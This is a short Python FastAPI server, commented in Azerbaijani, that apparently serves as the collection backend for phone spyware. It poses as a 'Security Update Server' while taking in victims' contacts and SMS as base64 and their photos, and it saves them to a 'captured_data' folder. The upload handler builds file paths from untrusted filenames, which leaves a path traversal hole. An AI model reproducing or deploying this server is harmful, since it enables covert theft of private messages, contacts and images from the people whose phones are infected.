from fastapi import FastAPI, UploadFile, File, Form
import uvicorn
import os
import base64

app = FastAPI()

# Məlumatların yadda saxlanacağı qovluqlar
UPLOAD_DIR = "captured_data"
if not os.path.exists(UPLOAD_DIR):
    os.makedirs(UPLOAD_DIR)

@app.get("/")
def home():
    return {"status": "System Online", "message": "Security Update Server is active"}

# Kontaktlar və SMS-lər üçün endpoint
@app.post("/sync/logs")
async def sync_logs(data: str = Form(...), type: str = Form(...)):
    # Gələn şifrəli (Base64) məlumatı oxuyuruq
    decoded_data = base64.b64decode(data).decode('utf-8')
    
    file_path = os.path.join(UPLOAD_DIR, f"{type}.txt")
    with open(file_path, "a", encoding="utf-8") as f:
        f.write(f"--- New Log ---\n{decoded_data}\n\n")
    
    return {"status": "success"}

# Şəkillər üçün endpoint
@app.post("/sync/media")
async def sync_media(file: UploadFile = File(...)):
    file_path = os.path.join(UPLOAD_DIR, file.filename)
    with open(file_path, "wb") as f:
        f.write(await file.read())
    
    return {"status": "media_captured"}

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=8000)